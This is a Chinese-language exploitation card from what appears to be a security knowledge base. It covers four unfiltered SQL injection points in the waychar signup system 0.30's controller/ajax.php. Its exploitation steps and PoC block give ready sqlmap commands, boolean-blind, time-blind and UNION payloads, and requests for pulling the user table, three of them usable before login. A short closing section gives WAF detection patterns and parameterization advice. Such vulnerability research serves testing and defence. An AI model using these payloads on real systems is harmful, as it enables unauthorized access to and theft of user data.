---
id: web-generic-sqli-waychar-ajax-controller-multi-action-concat
title: waychar 报名系统 0.30 controller/ajax.php 四处未过滤拼接：登录/找回密码/改密/活动详情 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: waychar-ajax-unfiltered-concat-multi-sink
tags:
- php
- sqli
- mysql
- cms
- signup-system
- sqlmap
- union
- time-blind
- pre-auth
affected_versions: VER 0.30
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V954
  verified_at: '2026-11-18T05:45:45+08:00'
  notes: 已对照原文与图01-15核对：图05确认login_check的username三列拼接SQL、图04 sqlmap时间盲注；图08/09确认findpwdcheck的mobi拼接与布尔+时间盲注；图10/11确认my_setting_password_edit的password_new→password_o拼接、sleep(5)响应5秒、pwd_o==COOKIE[password_o]判断、id取自COOKIE；图12-14确认race_msg数字型id、7列与union user()回显；affected_versions『VER 0.30』与标题及图01 CNVD列表一致。补充边界：原文总结称6处但正文仅展示5处（前台4+后台1），已在卡内注明未展示的第6处不收录。未验证点：未本地复现。后台mobi注入见关联卡。
url: /docs/web/generic/sqli/web-generic-sqli-waychar-ajax-controller-multi-action-concat/
draft: false
kb_aliases:
- waychar SQL注入
- 报名系统 SQL注入
- login_check username 注入
- findpwdcheck mobi 注入
- race_msg id 联合注入
- my_setting_password_edit password_new 注入
---

## 一句话结论

waychar 报名系统 0.30 的 `controller/ajax.php` 对多个 action 的请求参数不做任何过滤就直接拼进 SQL：`login_check` 的 `username`、`findpwdcheck` 的 `mobi`、`my_setting_password_edit` 的 `password_new`、`race_msg` 的 `id` 均可注入；其中登录、找回密码、活动详情位于前台，登录前即可利用，活动详情可直接 UNION 回显 `user()`，登录/找回密码可用 sqlmap 时间盲注或布尔盲注，改密处为登录后的时间盲注。

## 原理

- 源码中 `get()` 取参后没有过滤/转义，参数直接出现在 SQL 字符串里，单引号可闭合（数字型 `id` 连引号都不需要）。
- **登录**（约 24–58 行）：`$username = get($_GET['username'])`，SQL 为 `select * from w_user where (username = '$username' or mobi = '$username' or email = '$username') and password = '$password'`。`username` 同时用于用户名/手机号/邮箱三列匹配，注入后影响整条登录查询；`types=admin` 分支另有 `option_setting['admin_pass']` 直接比较。sqlmap 确认 `username` 为 MySQL >= 5.0.12 时间盲注。
- **找回密码**（约 12–23 行）：`$mobi = get($_REQUEST['mobi'])`，SQL 为 `select password_o from w_user where mobi = '$mobi'`，查询结果被拼进短信内容发送，sqlmap 确认布尔盲注与时间盲注。
- **修改密码**（约 100–113 行）：`$password_o = get($_REQUEST['password_new'])`，SQL 为 `update w_user set password_o = '$password_o', password = '$password' where id = ` . `$_COOKIE['id']`；只有当 `$pwd_o == $_COOKIE['password_o']`（松散比较）通过才执行。`password_new` 直接进入 `$password_o`，可用时间盲注确认执行。
- **活动详情**（约 136–142 行）：`$id = get($_GET['id'])`，SQL 为 `select contant_c from race where id =$id`，数字型注入；`id=57 order by 1..7` 正常、8 列异常，说明查询 7 列，可直接 UNION 回显。
- 文章总结指出源码基本对所有参数都没有过滤，因此同一产品中多个接口均可注入；本卡收录前台 `ajax.php` 的四处，后台另一处见关联卡。原文总结称本次共复现 6 处，但正文只展示了 5 个注入点（前台 4 + 后台 1），未展示的第 6 处不收录、不臆测。

## 触发条件

- 目标运行 waychar 报名系统 VER 0.30（PHP + MySQL）。
- `controller/ajax.php` 对应 action 可未授权访问（登录/找回密码/活动详情）；修改密码需要有效登录会话（Cookie 中 `id`、`password_o`）。
- 数据库账号有对应表读写权限（登录/找回/活动为 SELECT，改密为 UPDATE）。

## 利用步骤

1. **登录处**：抓取 `GET /index.php?c=ajax&action=login_check&username=<手机号>&password=<口令>&types=adm`，保存为请求文件，用 sqlmap 指定 `username` 注入（`sqlmap -r login.txt -p username`），确认时间盲注后可跑库表；该接口在登录前可达，适合未授权数据提取。
2. **找回密码处**：抓取 `GET /index.php?c=ajax&action=findpwdcheck&mobi=<手机号>`，`sqlmap -r findpwd.txt -p mobi`；布尔盲注 payload 如 `mobi=13435627874' AND 7675=7675 AND 'XsWt'='XsWt`，也可用时间盲注。
3. **修改密码处**：先正常登录拿到 Cookie，再抓 `c=home&action=my_setting_password_edit` 请求；在 `password_new` 放时间盲注 payload `12345678'and(select*from(select+sleep(5))a/**/union/**/select+1)='`，响应返回 `1` 且耗时约 5 秒即命中；`pwd_o` 与 Cookie 中的 `password_o` 保持一致以通过比较。
4. **活动详情处**：先 `GET /index.php?c=race&action=race_msg&id=57 order by 1,2,3,4,5,6,7` 确认正常，再用 `id=57 order by 1,2,3,4,5,6,7,8` 判断列数异常；最后 `id=57 union select 1,2,3,4,5,user(),7` 在页面对应字段回显数据库用户（如 `root@localhost`）。
5. 用 sqlmap 或 UNION 继续提取 `w_user`、`race` 等表数据。

## PoC

```text
# 登录处（未授权，时间盲注）
GET /index.php?c=ajax&action=login_check&username=13435627874&password=12345678&types=adm
python3 sqlmap.py -r login.txt -p username

# 找回密码处（未授权，布尔/时间盲注）
GET /index.php?c=ajax&action=findpwdcheck&mobi=13435627874
python3 sqlmap.py -r findpwd.txt -p mobi

# 修改密码处（登录后，时间盲注；password_new）
GET /index.php?c=home&action=my_setting_password_edit&pwd_o=12345678&password_new=12345678'and(select*from(select+sleep(5))a/**/union/**/select+1)='

# 活动详情处（未授权，7 列 UNION 回显）
GET /index.php?c=race&action=race_msg&id=57 union select 1,2,3,4,5,user(),7
```

## 变体与关联

- 后台会员管理搜索 `mobi` 注入见 `web-generic-sqli-waychar-admin-user-list-mobi-union`（同一产品另一文件 `controller/user.php`）。
- 登录处注入也可尝试认证绕过（布尔条件恒真），但本次复现仅用 sqlmap 做数据提取，未验证绕过。
- 修改密码处还存在 `id` 直接取自 Cookie 且不加引号的问题，若 Cookie 可被篡改则可能影响其他用户，但原文未验证，本卡不将其作为已证实结论。
- 通用手法可参考 SQL 注入目录中的 UNION 列数判断、时间盲注与 sqlmap 请求文件复用类卡片。

## 检测与防御

- 全部 SQL 使用 PDO/预处理参数化，禁止把请求参数拼进 SQL；登录查询中用户名/手机号/邮箱多列匹配也应参数化。
- `get()` 等输入函数不能代替转义；统一使用白名单校验（手机号、数字 id、枚举 types）。
- 数据库最小权限：Web 账号仅授予必要表的 SELECT/UPDATE，禁用 FILE/堆叠；关闭详细数据库报错。
- 检测：WAF 对 `union select`、`sleep(`、`and(select` 等模式告警；审计 `ajax.php` 各 action 的高频异常请求与响应时间；代码审计重点检查 `controller/ajax.php` 与 `controller/user.php` 中的字符串拼接 SQL。
- 升级/替换该系统；若无法修改源码，至少在网关层限制 `c=ajax` 参数的字符集与长度。
